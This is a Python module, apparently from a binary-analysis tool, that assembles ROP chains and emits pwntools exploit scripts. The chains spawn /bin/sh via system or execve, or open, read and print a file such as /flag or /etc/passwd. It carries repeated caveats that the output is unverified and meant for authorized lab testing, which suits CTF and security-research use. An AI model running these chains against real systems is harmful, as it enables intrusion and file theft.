"""Construct ordered ROP chains from already-discovered gadgets.

Pure/static output generation. No chain is sent anywhere, no target-derived code
is executed, no exploitation is verified. Byte-scan-derived and external-tool
gadgets retain their provenance; Capstone can check instruction boundaries but
not runtime reachability. Generated pwntools output is *text* for separately
authorized disposable-lab testing after independent review.
"""

from __future__ import annotations

from typing import Any

X86_64_EXECVE_SYSCALL = 59
X86_64_SYS_READ = 0
X86_64_SYS_WRITE = 1
X86_64_SYS_OPEN = 2

GOALS = ("system", "execve", "orw")

CAVEATS = [
    "Chains are statically inferred from discovered gadget addresses; instruction boundary checks (when Capstone "
    "is available) are not runtime reachability or exploitation checks.",
    "No output claims a working exploit, shell, sandboxing, libc version, leak, validated printf offset, or runtime test.",
    "PIE/ASLR: addresses are file/image-relative unless otherwise noted; obtain a separate leak of the runtime base; "
    "non-PIE uses absolute addresses. Add a stack `ret` for alignment if runtime testing shows it's needed.",
    "OVERWRITE OFFSET must come from a separate measured disassembly/dynamic analysis; it is not inferred here.",
    "Source honesty: byte-scan-derived offsets may be mid-instruction; external ROPgadget/ropper results are "
    "disassembler-derived; neither means BattaR runtime validation. Verify instruction boundaries and context.",
    "Generated pwntools script is unverified output; run only in a separately authorized disposable lab after review.",
]


def _norm_goal(goal: str) -> str:
    normalized = (goal or "").strip().lower().replace(" ", "")
    aliases = {
        'system("/bin/sh")': "system",
        "system('/bin/sh')": "system",
        "system_binsh": "system",
        "system_bin_sh": "system",
        "system": "system",
        "execve": "execve",
        "execve_binsh": "execve",
        'execve("/bin/sh",0,0)': "execve",
        "orw": "orw",
        "open_read_write": "orw",
    }
    return aliases.get(normalized, normalized)


def _addr(step_name: str, address: int) -> dict[str, Any]:
    return {"kind": "address", "name": step_name, "address": int(address)}


def _gadget(step_name: str, address: int, *, source: str = "byte_scan_or_external") -> dict[str, Any]:
    return {"kind": "gadget", "name": step_name, "address": int(address), "source": source}


def _value(value: int, *, name: str = "value", signed: bool = False) -> dict[str, Any]:
    return {"kind": "value", "name": name, "value": int(value), "signed": signed}


def _unavailable(goal: str, missing: list[str], *, bits: int, reason: str | None = None) -> dict[str, Any]:
    return {
        "available": False,
        "goal": goal,
        "bits": bits,
        "steps": [],
        "missing": missing,
        "reason": reason or "required gadgets/symbols/values are not available; no chain fabricated",
        "script": "",
        "caveats": list(CAVEATS),
        "runtime_verified": False,
        "instruction_boundary_verified": None,
        "format": "ELF",
    }


def build_rop_chain(
    goal: str = "system",
    *,
    bits: int = 64,
    gadgets: dict[str, list[int]] | None = None,
    symbols: dict[str, int] | None = None,
    plt: dict[str, int] | None = None,
    binsh_addr: int | None = None,
    bss_addr: int | None = None,
    path_addr: int | None = None,
    pie: bool = False,
    instruction_boundary_verified: dict[int, bool] | None = None,
    external_disassembler_derived: bool | set[int] | frozenset[int] | list[int] = False,
) -> dict[str, Any]:
    """Return an ordered chain for ``system`` / ``execve`` / ``orw``.

    `system("/bin/sh")` is accepted as an alias for `system`. For `orw`, an
    existing readable path string is expected at `path_addr` (searched `/flag`,
    `flag`, `/etc/passwd`, or injected separately); `bss_addr` receives read
    data. `fd=3` is an explicitly listed assumption (`open` returned 3), not a
    checked value. No syscall chain is produced if any required component is
    absent. `instruction_boundary_verified` maps gadget address -> observed
    instruction start when Capstone can verify it; absence remains unknown.
    """
    original_goal = goal
    goal = _norm_goal(goal)
    if goal not in GOALS:
        return _unavailable(original_goal, [], bits=bits, reason=f"unsupported goal; choose one of {GOALS}")
    if bits not in (32, 64):
        return _unavailable(original_goal, [], bits=bits, reason="only x86-32/x86-64 are supported")

    gadgets = {name: sorted(set(addresses)) for name, addresses in (gadgets or {}).items()}
    symbols = {name: int(address) for name, address in (symbols or {}).items() if address is not None}
    plt = {name: int(address) for name, address in (plt or {}).items() if address is not None}
    instruction_boundary_verified = dict(instruction_boundary_verified or {})

    def first_gadget(name: str) -> int | None:
        addrs = gadgets.get(name) or []
        return int(addrs[0]) if addrs else None

    def first_address(names: list[str]) -> int | None:
        for name in names:
            if name in plt and plt[name] is not None:
                return plt[name]
            if name in symbols and symbols[name] is not None:
                return symbols[name]
        return None

    def gadget(name: str, missing: list[str]) -> int | None:
        address = first_gadget(name)
        if address is None:
            missing.append(f"gadget:{name}")
        return address

    def source_kind(address: int | None) -> str:
        if address is None:
            return "byte_scan_or_external"
        if isinstance(external_disassembler_derived, (set, frozenset, list)):
            return "external_disassembler" if int(address) in set(external_disassembler_derived) else "byte_scan"
        if external_disassembler_derived:
            return "external_disassembler"
        return "byte_scan_or_external"

    steps: list[dict[str, Any]] = []
    missing: list[str] = []

    if goal == "system":
        target = first_address(["system", "system@plt"])
        if target is None:
            missing.append("symbol_or_plt:system")
        if binsh_addr is None:
            missing.append("value:/bin/sh address")
        if bits == 32:
            ret_after = first_gadget("ret")
            if ret_after is None:
                ret_after = 0
            if target is not None and binsh_addr is not None:
                # i386 cdecl: ret2system; `return address` placeholder is not
                # part of chain correctness for a crashing test; use `ret`
                # address if known else `0`, clearly left for runtime checks.
                steps.extend([
                    _addr("system", target),
                    _addr("return address (unverified; use a safe gadget if returning)", ret_after),
                    _addr("char *command = /bin/sh", binsh_addr),
                ])
        else:
            pop_rdi = gadget("pop rdi; ret", missing)
            ret = first_gadget("ret")
            if target is not None and binsh_addr is not None and pop_rdi is not None:
                steps.append(_gadget("pop rdi; ret", pop_rdi, source=source_kind(pop_rdi)))
                steps.append(_addr("command = /bin/sh", binsh_addr))
                if ret is not None:
                    steps.append(_gadget("ret (stack alignment; runtime-conditional)", ret, source=source_kind(ret)))
                steps.append(_addr("system", target))
    elif goal == "execve":
        if binsh_addr is None:
            missing.append("value:/bin/sh address")
        if bits == 32:
            return _unavailable(original_goal, missing + ["x86-32 execve chain not generated; use verified syscall gadgets"],
                                bits=bits, reason="x86-32 `execve` isn't emitted without verified argument/calling layout")
        if bits == 64:
            pop_rdi = gadget("pop rdi; ret", missing)
            pop_rsi = gadget("pop rsi; ret", missing)
            pop_rdx = gadget("pop rdx; ret", missing)
            target = first_address(["execve", "execve@plt"])

            if target is not None:
                # libc execve(const char *path, char *const argv[], char *const envp[])
                if all(part is not None for part in (pop_rdi, pop_rsi, pop_rdx, binsh_addr)):
                    steps.extend([
                        _gadget("pop rdi; ret", pop_rdi, source=source_kind(pop_rdi)),
                        _addr("filename = /bin/sh", binsh_addr),
                        _gadget("pop rsi; ret", pop_rsi, source=source_kind(pop_rsi)),
                        _value(0, name="argv = NULL"),
                        _gadget("pop rdx; ret", pop_rdx, source=source_kind(pop_rdx)),
                        _value(0, name="envp = NULL"),
                        _addr("execve", target),
                    ])
            else:
                syscall = gadget("syscall", missing)
                pop_rax = gadget("pop rax; ret", missing)
                if all(part is not None for part in (pop_rax, pop_rdi, pop_rsi, pop_rdx, syscall, binsh_addr)):
                    steps.extend([
                        _gadget("pop rax; ret", pop_rax, source=source_kind(pop_rax)),
                        _value(X86_64_EXECVE_SYSCALL, name="__NR_execve"),
                        _gadget("pop rdi; ret", pop_rdi, source=source_kind(pop_rdi)),
                        _addr("filename = /bin/sh", binsh_addr),
                        _gadget("pop rsi; ret", pop_rsi, source=source_kind(pop_rsi)),
                        _value(0, name="argv = NULL"),
                        _gadget("pop rdx; ret", pop_rdx, source=source_kind(pop_rdx)),
                        _value(0, name="envp = NULL"),
                        _gadget("syscall", syscall, source=source_kind(syscall)),
                    ])
                elif target is None:
                    missing.append("symbol_or_plt:execve or syscall chain components")
    elif goal == "orw":
        if bits != 64:
            return _unavailable(original_goal, ["x86-64 syscall ORW only"], bits=bits)
        pop_rax = gadget("pop rax; ret", missing)
        pop_rdi = gadget("pop rdi; ret", missing)
        pop_rsi = gadget("pop rsi; ret", missing)
        pop_rdx = gadget("pop rdx; ret", missing)
        syscall = gadget("syscall", missing)
        if path_addr is None:
            missing.append("value:PATH address (searched common names or injected separately)")
        if bss_addr is None:
            missing.append("value:BSS scratch address")
        if not missing:
            read_size = 0x100
            # `orw` assumes fd == 3 after successful `open`; this is not checked.
            steps.extend([
                _gadget("pop rax; ret", pop_rax, source=source_kind(pop_rax)),
                _value(X86_64_SYS_OPEN, name="__NR_open"),
                _gadget("pop rdi; ret", pop_rdi, source=source_kind(pop_rdi)),
                _addr("PATH", path_addr),
                _gadget("pop rsi; ret", pop_rsi, source=source_kind(pop_rsi)),
                _value(0, name="flags = O_RDONLY"),
                _gadget("syscall", syscall, source=source_kind(syscall)),
            ])
            steps.extend([
                _gadget("pop rax; ret", pop_rax, source=source_kind(pop_rax)),
                _value(X86_64_SYS_READ, name="__NR_read"),
                _gadget("pop rdi; ret", pop_rdi, source=source_kind(pop_rdi)),
                _value(3, name="fd (assumed; not checked)"),
                _gadget("pop rsi; ret", pop_rsi, source=source_kind(pop_rsi)),
                _addr("scratch buffer", bss_addr),
                _gadget("pop rdx; ret", pop_rdx, source=source_kind(pop_rdx)),
                _value(read_size, name="read size"),
                _gadget("syscall", syscall, source=source_kind(syscall)),
            ])
            steps.extend([
                _gadget("pop rax; ret", pop_rax, source=source_kind(pop_rax)),
                _value(X86_64_SYS_WRITE, name="__NR_write"),
                _gadget("pop rdi; ret", pop_rdi, source=source_kind(pop_rdi)),
                _value(1, name="fd = stdout"),
                _gadget("pop rsi; ret", pop_rsi, source=source_kind(pop_rsi)),
                _addr("scratch buffer", bss_addr),
                _gadget("pop rdx; ret", pop_rdx, source=source_kind(pop_rdx)),
                _value(read_size, name="write size"),
                _gadget("syscall", syscall, source=source_kind(syscall)),
            ])

    if missing or not steps:
        result = _unavailable(original_goal, sorted(set(missing)) or ["no chain components"], bits=bits)
        result["goal"] = goal
        return result

    used_gadgets = [int(step["address"]) for step in steps if step["kind"] == "gadget"]
    verification = []
    for address in used_gadgets:
        if isinstance(external_disassembler_derived, (set, frozenset, list)):
            source = "external_disassembler" if int(address) in set(external_disassembler_derived) else "byte_scan"
        else:
            source = "external_disassembler" if external_disassembler_derived else "byte_scan_or_external"
        verification.append({
            "address": address,
            "instruction_boundary_verified": instruction_boundary_verified.get(address),
            "runtime_reachability_verified": False,
            "runtime_verified": False,
            "source": source,
        })

    result = {
        "available": True,
        "goal": goal,
        "bits": bits,
        "steps": steps,
        "missing": [],
        "reason": None,
        "script": render_rop_pwntools(steps, bits=bits, pie=pie, goal=goal),
        "caveats": list(CAVEATS),
        "runtime_verified": False,
        "instruction_boundary_verified": verification,
        "format": "ELF",
    }
    if goal == "orw":
        result["assumptions"] = ["fd == 3 after open", "PATH contains readable attacker-selected file",
                                 "scratch buffer has room for 0x100 bytes", "output fd == 1"]
    return result


def render_rop_pwntools(steps: list[dict[str, Any]], *, bits: int, pie: bool, goal: str) -> str:
    """Render a standalone *unexecuted* pwntools script for separate review."""
    pack = "p64" if bits == 64 else "p32"
    pieces: list[str] = []
    for step in steps:
        if step["kind"] == "value":
            pieces.append(str(int(step["value"])))
        elif step["kind"] in ("address", "gadget"):
            address = int(step["address"])
            expression = f"{hex(address)} + RUNTIME_BASE" if pie else hex(address)
            pieces.append(f"{pack}({expression})")
    chain_lines = [f"    {piece}," for piece in pieces] or ["    # no chain"]
    return "\n".join([
        "from pwn import *",
        "",
        "# UNVERIFIED generated ROP chain; review + test only in an authorized disposable lab.",
        "# No target has been executed by BattaR. Nothing here proves shell/ORW/exploitation.",
        f"ELF_PATH = {sys_path_placeholder()}",
        "PACK = " + pack,
        f"# Goal: {goal}",
        "OFFSET = 0  # set measured overwrite offset separately; unverified",
        "RUNTIME_BASE = 0x0  # required runtime base leak for PIE/ASLR" if pie else "RUNTIME_BASE = 0",
        "",
        *[f"# {step['name']}: {step.get('address', step.get('value', ''))}"
          for step in steps],
        "",
        "chain = [",
        *chain_lines,
        "]",
        "payload = b'A' * OFFSET + b''.join(chain)",
        "",
        "# Choose transport; this example uses process only for separately authorized testing.",
        "p = process(ELF_PATH)",
        "p.sendline(payload)",
        "p.interactive()",
    ]) + "\n"


def sys_path_placeholder() -> str:
    return "'./target'  # set path"